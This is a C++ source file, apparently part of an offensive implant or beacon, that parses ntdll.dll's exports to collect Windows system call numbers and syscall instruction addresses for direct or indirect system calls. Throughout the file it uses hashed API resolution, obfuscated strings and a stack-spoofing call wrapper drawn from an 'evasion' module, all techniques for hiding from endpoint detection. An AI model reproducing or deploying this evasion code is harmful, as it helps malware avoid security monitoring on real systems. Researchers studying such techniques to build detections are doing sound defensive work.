#include "Syscalls.h"
#include "crt/vector.h"
#include "crt/Mystring.h"
#include "Utils/obfuscate.h"
#include "api_resolver/resolver.h"
#include "evasion/spoof/spoof_beacon.h"

#include <windows.h>

static int my_strncmp(const char* a, const char* b, usize n) {
    for (usize i = 0; i < n; ++i) {
        if (a[i] != b[i]) return (unsigned char)a[i] - (unsigned char)b[i];
        if (a[i] == 0) return 0;
    }
    return 0;
}

struct RawEntry {
    DWORD rva;
    DWORD hash;
    PVOID funcAddr;
    PVOID syscallAddr;
    DWORD ssn;
};

SyscallTableByHash g_Table;

bool BuildSyscallTable(const wchar_t* moduleName, SyscallTableByHash& out)
{
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;

    typedef HMODULE (WINAPI *pGetModuleHandleW)(LPCWSTR);
    pGetModuleHandleW MyGetModuleHandleW =
        (pGetModuleHandleW)GetExportByHash(k32, H_GETMODULEHANDLEW);
    if (!MyGetModuleHandleW) return false;

    HMODULE h = (HMODULE)SpoofV(MyGetModuleHandleW, moduleName);
    if (!h) return false;

    auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(h);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;

    auto nt = reinterpret_cast<PIMAGE_NT_HEADERS>(
        reinterpret_cast<BYTE*>(h) + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

    auto expDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!expDir.VirtualAddress || !expDir.Size) return false;

    auto exp = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(
        reinterpret_cast<BYTE*>(h) + expDir.VirtualAddress);

    auto names     = reinterpret_cast<DWORD*>(reinterpret_cast<BYTE*>(h) + exp->AddressOfNames);
    auto ordinals  = reinterpret_cast<WORD* >(reinterpret_cast<BYTE*>(h) + exp->AddressOfNameOrdinals);
    auto functions = reinterpret_cast<DWORD*>(reinterpret_cast<BYTE*>(h) + exp->AddressOfFunctions);

    const char* s_nt = AY_OBFUSCATE("Nt");

    Vector<RawEntry> raw;

    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        const char* name = reinterpret_cast<const char*>(
            reinterpret_cast<BYTE*>(h) + names[i]);

        if (my_strncmp(name, s_nt, 2) != 0) continue;

        DWORD rva = functions[ordinals[i]];
        if (rva == 0) continue;

        if (rva >= expDir.VirtualAddress &&
            rva <  expDir.VirtualAddress + expDir.Size) continue;

        PBYTE func = reinterpret_cast<PBYTE>(h) + rva;

        DWORD ssn = 0;
        bool foundSsn = false;
        for (int off = 0; off < 32; ++off) {
            if (func[off] == 0xB8) {
                ssn = *(DWORD*)(func + off + 1);
                foundSsn = true;
                break;
            }
        }
        if (!foundSsn) continue;

        PVOID sc = nullptr;
        for (int off = 0; off < 31; ++off) {
            if (func[off] == 0x0F && func[off + 1] == 0x05) {
                sc = func + off;
                break;
            }
        }

        if (!sc) continue;

        RawEntry e;
        e.rva         = rva;
        e.hash        = HashName(name);
        e.funcAddr    = func;
        e.syscallAddr = sc;
        e.ssn         = ssn;
        raw.push_back(e);

        if (!out.gate) out.gate = sc;
    }

    for (usize i = 1; i < raw.size(); ++i) {
        RawEntry key = raw[i];
        usize j = i;
        while (j > 0 && raw[j - 1].rva > key.rva) {
            raw[j] = raw[j - 1];
            --j;
        }
        raw[j] = key;
    }

    for (usize i = 0; i < raw.size(); ++i) {
        bool dup = false;
        for (usize k = 0; k < out.entries.size(); ++k) {
            if (out.entries[k].hash == raw[i].hash) {
                dup = true;
                break;
            }
        }
        if (dup) {
            continue;
        }

        SyscallEntry e;
        e.ssn         = raw[i].ssn;
        e.funcRva     = raw[i].rva;
        e.hash        = raw[i].hash;
        e.funcAddr    = raw[i].funcAddr;
        e.syscallAddr = raw[i].syscallAddr;
        out.entries.push_back(e);
    }

    return true;
}

bool EnsureSyscallTable()
{
    if (g_Table.entries.empty()) {

        wchar_t s_ntdll[10];
        s_ntdll[0] = L'n';
        s_ntdll[1] = L't';
        s_ntdll[2] = L'd';
        s_ntdll[3] = L'l';
        s_ntdll[4] = L'l';
        s_ntdll[5] = L'.';
        s_ntdll[6] = L'd';
        s_ntdll[7] = L'l';
        s_ntdll[8] = L'l';
        s_ntdll[9] = L'\0';

        BuildSyscallTable(s_ntdll, g_Table);
    }
    return !g_Table.entries.empty();
}

const SyscallEntry* FindSyscallByHash(const SyscallTableByHash& table, DWORD hash)
{
    for (usize i = 0; i < table.entries.size(); ++i) {
        if (table.entries[i].hash == hash) return &table.entries[i];
    }
    return nullptr;
}
